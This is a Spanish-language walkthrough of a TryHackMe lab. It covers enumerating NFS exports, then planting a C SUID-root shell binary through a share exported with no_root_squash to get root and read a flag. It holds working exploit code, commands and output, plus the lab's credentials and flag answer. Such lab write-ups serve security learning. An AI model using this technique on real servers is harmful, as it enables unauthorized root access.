# NFS no_root_squash PrivEsc - TryHackMe

Sala de TryHackMe. IP: `10.66.155.98` — usuario `karen` / `Password1`.
Objetivo: escalar a **root** explotando `no_root_squash` en NFS y leer `flag7.txt`.
Flag obtenida: `THM-89384012`.

## 1. Conexión y punto de partida

```bash
sshpass -p 'Password1' ssh karen@10.66.155.98
```

```bash
id
# uid=1001(karen) gid=1001(karen) groups=1001(karen)
```

## 2. Enumeración de shares

**En el atacante:**

```bash
showmount -e 10.66.155.98
```

```
Export list for 10.66.155.98:
/home/ubuntu/sharedfolder *
/tmp                      *
/home/backup              *
```

→ **3 shares montables.**

**En la víctima** (`/etc/exports` es legible por usuarios normales):

```bash
cat /etc/exports
```

```
/home/backup *(rw,sync,insecure,no_root_squash,no_subtree_check)
/tmp *(rw,sync,insecure,no_root_squash,no_subtree_check)
/home/ubuntu/sharedfolder *(rw,sync,insecure,no_root_squash,no_subtree_check)
```

→ **3 shares con `no_root_squash`.**

## 3. Localizar el flag

```bash
find / -name "flag7*" 2>/dev/null
# /home/matt/flag7.txt
```

No legible por `karen` → hace falta root.

## 4. ¿Por qué funciona `no_root_squash`?

Por defecto NFS **squash**a: convierte al `root` del cliente en `nfsnobody` y le
quita el bit SUID. Con `no_root_squash` esa conversión **no ocurre**, así que un
`root` del cliente es `root` en el servidor → podemos crear un binario **SUID root**
desde fuera.

## 5. Explotación

**Paso 1 — montar el share en el atacante** (se necesita `sudo` local):

```bash
sudo mkdir -p /tmp/opencode/nfs
sudo mount -t nfs -o vers=3,nolock \
    10.66.155.98:/home/ubuntu/sharedfolder /tmp/opencode/nfs
```

**Paso 2 — el binario SUID:**

```c
#include <stdio.h>
#include <stdlib.h>
#include <unistd.h>

int main(int argc, char **argv) {
    setuid(0);
    setgid(0);
    if (argc > 1) execv("/bin/sh", argv);
    system("/bin/sh");
    return 0;
}
```

**Paso 3 — compilar y subir al share:**

```bash
gcc -static -o nfsshell nfs.c
sudo cp nfs.c /tmp/opencode/nfs/nfs.c
sudo cp nfsshell /tmp/opencode/nfs/nfs
sudo chmod 4755 /tmp/opencode/nfs/nfs /tmp/opencode/nfs/nfs.c
```

> ⚠️ **Imprescindible `gcc -static`.** El primer intento falló:
> `/lib/x86_64-linux-gnu/libc.so.6: version 'GLIBC_2.34' not found`.
> Kali compila contra glibc 2.34 y la víctima (Ubuntu 20.04) trae **2.31**.
> Otras opciones: `-static` (lo resuelve), o compilar **en la propia víctima**
> (no tiene `gcc`, pero sí `python3` y `perl`).

> Ojo con el nombre de salida: si el directorio de mount se llama `nfs`,
> `gcc -o nfs` falla con *"Is a directory"*.

**Paso 4 — ejecutar en la víctima:**

```bash
ls -la /home/ubuntu/sharedfolder/
# -rwsr-xr-x 1 root root 779704  nfs      <-- SUID root, visible en la víctima
# -rwsr-xr-x 1 root root    221  nfs.c

/home/ubuntu/sharedfolder/nfs -c "id; cat /home/matt/flag7.txt"
```

**Salida:**

```
uid=0(root) gid=0(root) groups=0(root),1001(karen)
THM-89384012
```

No hizo falta transferir nada: al trabajar sobre el share montado, los archivos ya
están en el objetivo.

## 6. Respuestas de la sala

| Pregunta | Respuesta |
| --- | --- |
| ¿Cuántas shares montables? | **3** |
| ¿Cuántas con `no_root_squash`? | **3** |
| Shell root | ✅ `uid=0(root)` |
| ¿Contenido de `flag7.txt`? | **`THM-89384012`** |

## 7. Limpieza

```bash
sudo rm -f /tmp/opencode/nfs/nfs /tmp/opencode/nfs/nfs.c
sudo umount /tmp/opencode/nfs
```

## 8. Lecciones aprendidas

- `showmount -e <ip>` + `cat /etc/exports` = enumeración rápida; el segundo es
  legible por cualquier usuario local.
- **3 de 3 shares** con `no_root_squash` y `rw` → configuración totalmente abierta.
- `no_root_squash` permite **crear** SUID root desde fuera; es el vector clásico
  de labs y de sistemas de backup de red.
- **`gcc -static` obligatorio** cuando atacas desde una distro con glibc más nueva
  que la víctima.
- Compilar en la víctima (`gcc` ausente) → usar `python3`/`perl`, o un binario
  estático subido por el share.
- El bit SUID se aplica con `chmod 4755` **sobre el mount local**; se refleja
  inmediatamente en el servidor.

Ver también: `Comando Rapido/NFS.md` y `Comando Rapido/Sudo y su.md`.
